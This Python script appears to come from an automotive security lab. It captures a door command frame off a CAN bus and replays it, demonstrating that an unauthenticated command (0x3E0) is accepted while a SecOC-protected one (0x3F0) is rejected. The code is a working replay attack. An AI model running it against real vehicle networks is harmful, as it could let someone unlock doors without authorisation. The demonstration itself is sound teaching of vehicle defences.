#!/usr/bin/env python3
"""Attack 3: capture a door command off the bus and replay it.

Against the UNAUTHENTICATED command (0x3E0) this works: the ECU has no way to
tell a replay from the original. Against the SecOC command (0x3F0) it fails:
the replayed frame carries an old freshness counter, so the ECU rejects it.

Usage: replay_door.py [iface]   (then trigger a real command to capture)
"""

import socket
import struct
import sys

CAN_FRAME_FMT = "=IB3x8s"
CAN_FRAME_SIZE = struct.calcsize(CAN_FRAME_FMT)
PLAIN_ID = 0x3E0
SECURE_ID = 0x3F0


def main():
    iface = sys.argv[1] if len(sys.argv) > 1 else "vcan0"
    sniff = socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
    sniff.bind((iface,))
    print(f"[replay] listening on {iface} for a door command (0x3E0/0x3F0) ...")

    captured = None
    while captured is None:
        raw = sniff.recv(CAN_FRAME_SIZE)
        can_id, length, data = struct.unpack(CAN_FRAME_FMT, raw)
        cid = can_id & socket.CAN_SFF_MASK
        if cid in (PLAIN_ID, SECURE_ID):
            captured = raw
            kind = "PLAIN" if cid == PLAIN_ID else "SECURE"
            print(f"[replay] captured {kind} 0x{cid:03X}: {data[:length].hex()}")
    sniff.close()

    input("[replay] press Enter to replay the captured frame ...")
    tx = socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
    tx.bind((iface,))
    tx.send(captured)
    tx.close()
    print("[replay] replayed. Check the ECU: accepted (plain) or rejected (secure)?")


if __name__ == "__main__":
    main()
